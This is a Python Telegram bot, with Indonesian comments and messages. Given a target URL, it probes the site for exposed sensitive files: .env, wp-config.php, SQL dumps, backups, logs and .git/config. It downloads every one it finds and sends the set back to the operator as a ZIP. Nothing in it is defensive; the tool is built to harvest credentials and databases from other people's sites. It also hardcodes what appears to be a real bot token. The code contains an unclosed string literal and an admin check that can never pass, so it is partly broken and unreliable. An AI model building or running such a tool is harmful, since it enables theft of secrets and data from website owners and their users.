import os
import re
import json
import time
import zipfile
import requests
import threading
from datetime import datetime
from urllib.parse import urlparse, quote
from concurrent.futures import ThreadPoolExecutor

from telegram import Update
from telegram.ext import Application, CommandHandler, MessageHandler, ContextTypes, filters

# Config
TOKEN = "7983680897:AAHKuAyQzvtbQNAYd3HmMApzlQeIcDjLK7M"
ADMIN_ID = "7446655334"
USER_AGENT = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"

class AutoDorkDownloader:
    def __init__(self, url):
        self.url = url if url.startswith('http') else 'http://' + url
        self.domain = urlparse(self.url).netloc
        self.found_files = []
        self.downloaded_files = []
        
    def google_dork_search(self):
        """Auto generate and execute dorks"""
        dorks = [
            f'site:{self.domain} ext:sql | ext:db | ext:sqlite',
            f'site:{self.domain} ext:txt | ext:log | ext:ini',
            f'site:{self.domain} ext:env | ext:config | ext:yml',
            f'site:{self.domain} ext:zip | ext:rar | ext:tar.gz | ext:bak',
            f'site:{self.domain} "index of" "parent directory"',
            f'site:{self.domain} inurl:backup | inurl:dump | inurl:export',
            f'site:{self.domain} inurl:admin | inurl:login | inurl:panel',
            f'site:{self.domain} filetype:sql "INSERT INTO"',
            f'site:{self.domain} filetype:log "error" | "access"',
            f'site:{self.domain} filetype:env "DB_PASSWORD"',
            f'site:{self.domain} "backup.sql" | "database.sql"',
            f'site:{self.domain} ".env" | "config.php" | "settings.py",
            f'site:{self.domain} "wp-config.php" | "configuration.php"',
            f'site:{self.domain} "error.log" | "access.log"',
            f'site:{self.domain} "backup.zip" | "backup.rar"',
        ]
        
        for dork in dorks:
            self.search_with_dork(dork)
            time.sleep(0.5)  # Delay antar dork
        
        return self.found_files
    
    def search_with_dork(self, dork):
        """Search files using dork pattern"""
        try:
            # Simulate Google search results
            common_files = self.generate_files_from_dork(dork)
            
            for file_url in common_files:
                # Cek jika file ada
                if self.check_file_exists(file_url):
                    self.found_files.append({
                        'url': file_url,
                        'filename': file_url.split('/')[-1],
                        'type': file_url.split('.')[-1] if '.' in file_url else 'unknown'
                    })
                    
        except Exception as e:
            print(f"Error searching {dork}: {e}")
    
    def generate_files_from_dork(self, dork):
        """Generate possible file URLs from dork"""
        files = []
        domain = self.domain
        
        # Common paths
        paths = ['', '/', '/admin/', '/backup/', '/database/', '/sql/', 
                '/files/', '/uploads/', '/download/', '/config/',
                '/includes/', '/assets/', '/wp-content/uploads/']
        
        # Common filenames based on dork
        if 'ext:sql' in dork or 'database.sql' in dork:
            for path in paths:
                files.append(f"http://{domain}{path}backup.sql")
                files.append(f"http://{domain}{path}database.sql")
                files.append(f"http://{domain}{path}dump.sql")
                files.append(f"http://{domain}{path}data.sql")
        
        if 'ext:zip' in dork or 'backup.zip' in dork:
            for path in paths:
                files.append(f"http://{domain}{path}backup.zip")
                files.append(f"http://{domain}{path}site.zip")
                files.append(f"http://{domain}{path}database.zip")
        
        if '.env' in dork or 'config.php' in dork:
            for path in paths:
                files.append(f"http://{domain}{path}.env")
                files.append(f"http://{domain}{path}config.php")
                files.append(f"http://{domain}{path}configuration.php")
                files.append(f"http://{domain}{path}wp-config.php")
                files.append(f"http://{domain}{path}settings.py")
        
        if 'error.log' in dork or 'ext:log' in dork:
            for path in paths:
                files.append(f"http://{domain}{path}error.log")
                files.append(f"http://{domain}{path}access.log")
                files.append(f"http://{domain}{path}debug.log")
        
        if 'admin' in dork or 'login' in dork:
            files.append(f"http://{domain}/admin")
            files.append(f"http://{domain}/admin.php")
            files.append(f"http://{domain}/login")
            files.append(f"http://{domain}/login.php")
            files.append(f"http://{domain}/wp-admin")
            files.append(f"http://{domain}/administrator")
        
        # Tambahkan file umum lainnya
        common_files = [
            f"http://{domain}/robots.txt",
            f"http://{domain}/sitemap.xml",
            f"http://{domain}/.git/config",
            f"http://{domain}/phpinfo.php",
            f"http://{domain}/test.php",
            f"http://{domain}/info.php",
        ]
        files.extend(common_files)
        
        # Juga coba dengan https
        https_files = [f.replace('http://', 'https://') for f in files]
        files.extend(https_files)
        
        return list(set(files))
    
    def check_file_exists(self, url):
        """Check if file exists and accessible"""
        try:
            headers = {'User-Agent': USER_AGENT}
            response = requests.head(url, headers=headers, timeout=5, allow_redirects=True)
            
            if response.status_code == 200:
                content_type = response.headers.get('content-type', '')
                
                # Filter hanya file yang menarik
                interesting_types = [
                    'text/', 'application/', 'image/', 'archive',
                    'sql', 'database', 'backup', 'config', 'log'
                ]
                
                if any(t in content_type.lower() for t in interesting_types) or \
                   any(ext in url.lower() for ext in ['.sql', '.db', '.zip', '.rar', '.tar', '.gz', '.env', '.log', '.txt', '.php', '.json']):
                    return True
                    
        except:
            pass
        
        return False
    
    def download_all_files(self):
        """Download all found files"""
        with ThreadPoolExecutor(max_workers=10) as executor:
            for file_info in self.found_files:
                executor.submit(self.download_file, file_info)
        
        return self.downloaded_files
    
    def download_file(self, file_info):
        """Download single file"""
        try:
            url = file_info['url']
            filename = file_info['filename']
            
            # Buat nama file unik
            timestamp = datetime.now().strftime('%H%M%S')
            safe_name = re.sub(r'[^\w\-_.]', '_', filename)
            local_name = f"{timestamp}_{safe_name}"
            
            headers = {'User-Agent': USER_AGENT}
            response = requests.get(url, headers=headers, timeout=10, stream=True)
            
            if response.status_code == 200:
                with open(local_name, 'wb') as f:
                    for chunk in response.iter_content(chunk_size=8192):
                        if chunk:
                            f.write(chunk)
                
                self.downloaded_files.append({
                    'url': url,
                    'local_path': local_name,
                    'size': os.path.getsize(local_name)
                })
                
                print(f"Downloaded: {url}")
                
        except Exception as e:
            print(f"Failed to download {file_info['url']}: {e}")
    
    def create_zip(self):
        """Create ZIP of all downloaded files"""
        if not self.downloaded_files:
            return None
        
        timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
        zip_name = f"dork_results_{self.domain}_{timestamp}.zip"
        
        with zipfile.ZipFile(zip_name, 'w', zipfile.ZIP_DEFLATED) as zipf:
            for file_info in self.downloaded_files:
                zipf.write(file_info['local_path'], 
                          os.path.basename(file_info['local_path']))
        
        return zip_name
    
    def cleanup(self):
        """Cleanup downloaded files"""
        for file_info in self.downloaded_files:
            try:
                if os.path.exists(file_info['local_path']):
                    os.remove(file_info['local_path'])
            except:
                pass

# Telegram Bot
class DorkBot:
    def __init__(self):
        self.active = {}
    
    async def start(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        await update.message.reply_text(
            "🔍 **AUTO DORKING & DOWNLOAD BOT**\n\n"
            "Kirim URL target → Bot auto dorking → Download semua file → Kirim ZIP\n\n"
            "📁 **File yang dicari:**\n"
            "• .sql, .db, .sqlite (database)\n"
            "• .zip, .rar, .tar.gz (backup)\n"
            "• .env, .php, .json (config)\n"
            "• .log, .txt (logs)\n"
            "• Admin panels\n\n"
            "⚡ **Cara pakai:**\n"
            "1. Kirim URL website\n"
            "2. Bot auto search\n"
            "3. Download semua file\n"
            "4. Kirim ZIP hasil\n\n"
            "Contoh: `https://target.com`",
            parse_mode='Markdown'
        )
    
    async def handle_url(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        if update.effective_user.id != ADMIN_ID:
            await update.message.reply_text("❌ Akses ditolak!")
            return
        
        url = update.message.text.strip()
        user_id = update.effective_user.id
        
        if user_id in self.active:
            await update.message.reply_text("⏳ Masih proses sebelumnya...")
            return
        
        self.active[user_id] = True
        
        try:
            await update.message.reply_text(
                f"🚀 **MEMULAI AUTO DORKING**\n"
                f"🎯 Target: `{url}`\n"
                f"⏱️ Mulai: {datetime.now().strftime('%H:%M:%S')}\n\n"
                f"📊 **Proses:**\n"
                f"1. 🔍 Generate dork patterns\n"
                f"2. 🌐 Search files\n"
                f"3. ⬇️ Download files\n"
                f"4. 📦 Create ZIP\n"
                f"5. 📤 Send results\n\n"
                f"⏳ Mohon tunggu 1-2 menit...",
                parse_mode='Markdown'
            )
            
            # Jalankan dorking
            dorker = AutoDorkDownloader(url)
            
            # Step 1: Search files
            await update.message.reply_text("🔍 Mencari file dengan Google dork...")
            found_files = dorker.google_dork_search()
            
            if not found_files:
                await update.message.reply_text("❌ Tidak ditemukan file!")
                return
            
            await update.message.reply_text(f"✅ Ditemukan {len(found_files)} file")
            
            # Step 2: Download files
            await update.message.reply_text("⬇️ Mendownload file...")
            downloaded = dorker.download_all_files()
            
            if not downloaded:
                await update.message.reply_text("❌ Gagal mendownload file!")
                return
            
            await update.message.reply_text(f"✅ Berhasil download {len(downloaded)} file")
            
            # Step 3: Create ZIP
            await update.message.reply_text("📦 Membuat archive ZIP...")
            zip_file = dorker.create_zip()
            
            if not zip_file or not os.path.exists(zip_file):
                await update.message.reply_text("❌ Gagal membuat ZIP!")
                return
            
            # Step 4: Send ZIP
            await update.message.reply_text("📤 Mengirim hasil...")
            
            with open(zip_file, 'rb') as f:
                await update.message.reply_document(
                    document=f,
                    filename=os.path.basename(zip_file),
                    caption=f"📦 **HASIL AUTO DORKING**\n"
                           f"Target: {url}\n"
                           f"Files: {len(downloaded)}\n"
                           f"Size: {os.path.getsize(zip_file) // 1024} KB"
                )
            
            # Cleanup
            dorker.cleanup()
            if os.path.exists(zip_file):
                os.remove(zip_file)
            
            await update.message.reply_text("✅ **SELESAI!** Semua file telah dikirim dalam ZIP")
            
        except Exception as e:
            await update.message.reply_text(f"❌ Error: {str(e)}")
        finally:
            if user_id in self.active:
                del self.active[user_id]

def main():
    bot = DorkBot()
    
    app = Application.builder().token(TOKEN).build()
    app.add_handler(CommandHandler("start", bot.start))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, bot.handle_url))
    
    print("🤖 Auto Dorking Bot Started!")
    app.run_polling()

if __name__ == '__main__':
    main()